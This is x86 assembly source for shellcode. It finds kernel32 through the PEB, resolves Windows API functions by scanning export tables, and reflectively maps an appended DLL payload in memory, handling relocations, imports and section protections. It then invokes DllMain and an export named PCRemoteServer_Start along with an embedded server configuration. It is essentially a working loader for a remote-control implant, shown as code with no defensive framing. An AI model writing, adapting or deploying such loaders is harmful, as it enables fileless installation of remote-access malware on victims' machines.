.386
.model flat, stdcall
option casemap:none
ASSUME FS:NOTHING

.code
_shellcode_start PROC
    call base_label
base_label:
    pop ebp
    sub esp, 600h
    mov edi, esp

    xor eax, eax
    mov eax, dword ptr fs:[30h]
    mov eax, [eax+0Ch]
    mov esi, [eax+1Ch]
    lodsd
    mov eax, [eax]
    mov ebx, [eax+08h]

    lea esi, [ebp + (name_LoadLibraryA - base_label)]
    call resolve_export
    test eax, eax
    jz exit_shellcode
    mov [edi+00h], eax

    lea esi, [ebp + (name_GetProcAddress - base_label)]
    call resolve_export
    test eax, eax
    jz exit_shellcode
    mov [edi+04h], eax

    lea esi, [ebp + (name_VirtualAlloc - base_label)]
    call resolve_export
    test eax, eax
    jz exit_shellcode
    mov [edi+08h], eax

    lea esi, [ebp + (name_VirtualProtect - base_label)]
    call resolve_export
    test eax, eax
    jz exit_shellcode
    mov [edi+4Ch], eax

    lea esi, [ebp + (name_FlushInstructionCache - base_label)]
    call resolve_export
    test eax, eax
    jz exit_shellcode
    mov [edi+50h], eax

    lea esi, [ebp + (name_Sleep - base_label)]
    call resolve_export
    test eax, eax
    jz exit_shellcode
    mov [edi+48h], eax

    lea esi, [ebp + (payload_size - base_label)]
    mov ecx, [esi]
    add esi, 4
    mov [edi+0Ch], esi              ; payload raw DLL bytes
    mov [edi+10h], ecx              ; payload size including appended config

    mov ebx, [esi+3Ch]
    add ebx, esi
    mov [edi+14h], ebx              ; source NT headers

    mov eax, [ebx+50h]              ; SizeOfImage
    mov [edi+20h], eax
    add eax, 1000h                  ; room for appended config after image
    push 04h                        ; PAGE_READWRITE
    push 3000h                      ; MEM_COMMIT | MEM_RESERVE
    push eax
    push 0
    call dword ptr [edi+08h]
    test eax, eax
    jz exit_shellcode
    mov [edi+18h], eax              ; mapped base

    mov ebx, [edi+14h]
    mov ecx, [ebx+34h]              ; ImageBase
    mov edx, eax
    sub edx, ecx
    mov [edi+1Ch], edx              ; delta

    ; copy headers
    mov esi, [edi+0Ch]
    mov ecx, [ebx+54h]              ; SizeOfHeaders
    mov eax, [edi+18h]
    call copy_bytes

    ; copy sections
    mov ebx, [edi+14h]
    movzx ecx, word ptr [ebx+06h]   ; NumberOfSections
    mov [edi+24h], ecx
    movzx eax, word ptr [ebx+14h]   ; SizeOfOptionalHeader
    lea eax, [ebx+eax+18h]
    mov [edi+28h], eax              ; section header ptr
copy_sections_loop:
    cmp dword ptr [edi+24h], 0
    je copy_sections_done
    mov ebx, [edi+28h]
    mov ecx, [ebx+10h]              ; SizeOfRawData
    test ecx, ecx
    jz copy_section_next
    mov esi, [edi+0Ch]
    add esi, [ebx+14h]              ; PointerToRawData
    mov eax, [edi+18h]
    add eax, [ebx+0Ch]              ; VirtualAddress
    call copy_bytes
copy_section_next:
    add dword ptr [edi+28h], 28h
    dec dword ptr [edi+24h]
    jmp copy_sections_loop
copy_sections_done:

    ; copy appended EmbeddedServerConfig to mapped_base + SizeOfImage
    mov esi, [edi+0Ch]
    add esi, [edi+10h]
    sub esi, 10Ch                   ; sizeof(EmbeddedServerConfig) = 268
    mov eax, [edi+18h]
    add eax, [edi+20h]
    mov ecx, 10Ch
    call copy_bytes

    ; relocations
    cmp dword ptr [edi+1Ch], 0
    je reloc_done
    mov ebx, [edi+14h]
    mov eax, [ebx+0A0h]             ; Base Relocation Table RVA
    test eax, eax
    jz reloc_done
    mov ecx, [ebx+0A4h]             ; Base Relocation Table size
    test ecx, ecx
    jz reloc_done
    add eax, [edi+18h]
    mov [edi+30h], eax              ; block ptr
    add ecx, eax
    mov [edi+34h], ecx              ; end ptr
reloc_block_loop:
    mov ebx, [edi+30h]
    cmp ebx, [edi+34h]
    jae reloc_done
    mov ecx, [ebx+04h]              ; SizeOfBlock
    test ecx, ecx
    jz reloc_done
    sub ecx, 8
    shr ecx, 1
    mov [edi+38h], ecx              ; entry count
    lea edx, [ebx+08h]
    mov [edi+3Ch], edx              ; entry ptr
reloc_entry_loop:
    cmp dword ptr [edi+38h], 0
    je reloc_next_block
    mov edx, [edi+3Ch]
    movzx eax, word ptr [edx]
    mov ecx, eax
    shr ecx, 12
    cmp ecx, 3                      ; IMAGE_REL_BASED_HIGHLOW
    jne reloc_skip_entry
    and eax, 0FFFh
    mov ecx, [ebx]                  ; block VirtualAddress
    add ecx, eax
    add ecx, [edi+18h]
    mov eax, [edi+1Ch]
    add [ecx], eax
reloc_skip_entry:
    add dword ptr [edi+3Ch], 2
    dec dword ptr [edi+38h]
    jmp reloc_entry_loop
reloc_next_block:
    mov eax, [ebx+04h]
    add [edi+30h], eax
    jmp reloc_block_loop
reloc_done:

    ; imports
    mov ebx, [edi+14h]
    mov eax, [ebx+80h]              ; Import Directory RVA
    test eax, eax
    jz imports_done
    add eax, [edi+18h]
    mov [edi+30h], eax              ; descriptor ptr
import_desc_loop:
    mov ebx, [edi+30h]
    cmp dword ptr [ebx+0Ch], 0      ; Name
    je imports_done
    mov eax, [edi+18h]
    add eax, [ebx+0Ch]
    push eax
    call dword ptr [edi+00h]
    test eax, eax
    jz exit_shellcode
    mov [edi+34h], eax              ; hModule

    mov ecx, [ebx]                  ; OriginalFirstThunk
    test ecx, ecx
    jnz import_has_oft
    mov ecx, [ebx+10h]              ; FirstThunk
import_has_oft:
    add ecx, [edi+18h]
    mov [edi+38h], ecx              ; lookup thunk
    mov ecx, [ebx+10h]
    add ecx, [edi+18h]
    mov [edi+3Ch], ecx              ; IAT thunk
import_thunk_loop:
    mov esi, [edi+38h]
    mov eax, [esi]
    test eax, eax
    je import_next_desc
    test eax, 80000000h
    jz import_by_name
    and eax, 0FFFFh
    jmp import_resolve
import_by_name:
    add eax, [edi+18h]
    add eax, 2                      ; IMAGE_IMPORT_BY_NAME.Name
import_resolve:
    push eax
    push dword ptr [edi+34h]
    call dword ptr [edi+04h]
    test eax, eax
    jz exit_shellcode
    mov ecx, [edi+3Ch]
    mov [ecx], eax
    add dword ptr [edi+38h], 4
    add dword ptr [edi+3Ch], 4
    jmp import_thunk_loop
import_next_desc:
    add dword ptr [edi+30h], 14h
    jmp import_desc_loop
imports_done:

    ; The image is populated as RW. Tighten it to W^X protections before any
    ; mapped code runs: headers/config are read-only, code is RX, data is RW.
    mov ebx, [edi+14h]
    mov ecx, [ebx+54h]              ; SizeOfHeaders
    lea edx, [edi+54h]              ; old protection
    push edx
    push 02h                        ; PAGE_READONLY
    push ecx
    push dword ptr [edi+18h]
    call dword ptr [edi+4Ch]
    test eax, eax
    jz exit_shellcode

    mov ebx, [edi+14h]
    movzx ecx, word ptr [ebx+06h]   ; NumberOfSections
    mov [edi+24h], ecx
    movzx eax, word ptr [ebx+14h]   ; SizeOfOptionalHeader
    lea eax, [ebx+eax+18h]
    mov [edi+28h], eax              ; source section headers
protect_sections_loop:
    cmp dword ptr [edi+24h], 0
    je protect_sections_done
    mov ebx, [edi+28h]
    mov ecx, [ebx+08h]              ; VirtualSize
    cmp ecx, [ebx+10h]              ; SizeOfRawData
    jae protect_size_ready
    mov ecx, [ebx+10h]
protect_size_ready:
    test ecx, ecx
    jz protect_section_next
    mov [edi+5Ch], ecx

    mov eax, [edi+18h]
    add eax, [ebx+0Ch]              ; mapped section address
    mov [edi+60h], eax
    mov edx, [ebx+24h]              ; Characteristics

    test edx, 20000000h             ; IMAGE_SCN_MEM_EXECUTE
    jz protect_not_executable
    mov eax, 20h                    ; PAGE_EXECUTE_READ; never executable+writable
    jmp protect_apply
protect_not_executable:
    test edx, 80000000h             ; IMAGE_SCN_MEM_WRITE
    jz protect_read_test
    mov eax, 04h                    ; PAGE_READWRITE
    jmp protect_apply
protect_read_test:
    test edx, 40000000h             ; IMAGE_SCN_MEM_READ
    jz protect_no_access
    mov eax, 02h                    ; PAGE_READONLY
    jmp protect_apply
protect_no_access:
    mov eax, 01h                    ; PAGE_NOACCESS
protect_apply:
    lea edx, [edi+54h]
    push edx
    push eax
    push dword ptr [edi+5Ch]
    push dword ptr [edi+60h]
    call dword ptr [edi+4Ch]
    test eax, eax
    jz exit_shellcode
protect_section_next:
    add dword ptr [edi+28h], 28h
    dec dword ptr [edi+24h]
    jmp protect_sections_loop
protect_sections_done:

    ; EmbeddedServerConfig occupies the extra page after SizeOfImage.
    mov eax, [edi+18h]
    add eax, [edi+20h]
    lea edx, [edi+54h]
    push edx
    push 02h                        ; PAGE_READONLY
    push 1000h
    push eax
    call dword ptr [edi+4Ch]
    test eax, eax
    jz exit_shellcode

    push dword ptr [edi+20h]
    push dword ptr [edi+18h]
    push 0FFFFFFFFh                 ; current process pseudo handle
    call dword ptr [edi+50h]
    test eax, eax
    jz exit_shellcode

    ; call DllMain(mapped_base, DLL_PROCESS_ATTACH, NULL)
    mov ebx, [edi+14h]
    mov eax, [ebx+28h]              ; AddressOfEntryPoint
    test eax, eax
    jz call_export
    add eax, [edi+18h]
    push 0
    push 1
    push dword ptr [edi+18h]
    call eax
    test eax, eax
    jz exit_shellcode

call_export:
    mov ebx, [edi+18h]
    lea esi, [ebp + (name_PCRemoteServer_Start - base_label)]
    call resolve_export
    test eax, eax
    jz exit_shellcode
    call eax
    push 0FFFFFFFFh
    call dword ptr [edi+48h]

exit_shellcode:
    add esp, 600h
    ret

copy_bytes:
    push edi
    mov edi, eax
    rep movsb
    pop edi
    ret

resolve_export:
    push ebx
    push ecx
    push edx
    push esi
    push edi
    mov edi, esi
    mov edx, [ebx+3Ch]
    add edx, ebx
    mov edx, [edx+78h]
    test edx, edx
    jz resolve_not_found
    add edx, ebx
    mov ecx, [edx+18h]
    mov esi, [edx+20h]
    add esi, ebx
resolve_next:
    dec ecx
    js resolve_not_found
    mov eax, [esi+ecx*4]
    add eax, ebx
    push esi
    push edi
    mov esi, eax
compare_loop:
    mov al, [esi]
    cmp al, [edi]
    jne compare_no
    test al, al
    je compare_yes
    inc esi
    inc edi
    jmp compare_loop
compare_no:
    pop edi
    pop esi
    jmp resolve_next
compare_yes:
    pop edi
    pop esi
    mov esi, [edx+24h]
    add esi, ebx
    movzx ecx, word ptr [esi+ecx*2]
    mov esi, [edx+1Ch]
    add esi, ebx
    mov eax, [esi+ecx*4]
    add eax, ebx
    jmp resolve_done
resolve_not_found:
    xor eax, eax
resolve_done:
    pop edi
    pop esi
    pop edx
    pop ecx
    pop ebx
    ret

name_LoadLibraryA db 'LoadLibraryA',0
name_GetProcAddress db 'GetProcAddress',0
name_VirtualAlloc db 'VirtualAlloc',0
name_VirtualProtect db 'VirtualProtect',0
name_FlushInstructionCache db 'FlushInstructionCache',0
name_Sleep db 'Sleep',0
name_PCRemoteServer_Start db 'PCRemoteServer_Start',0
payload_size dd 053435250h
_shellcode_start ENDP
END

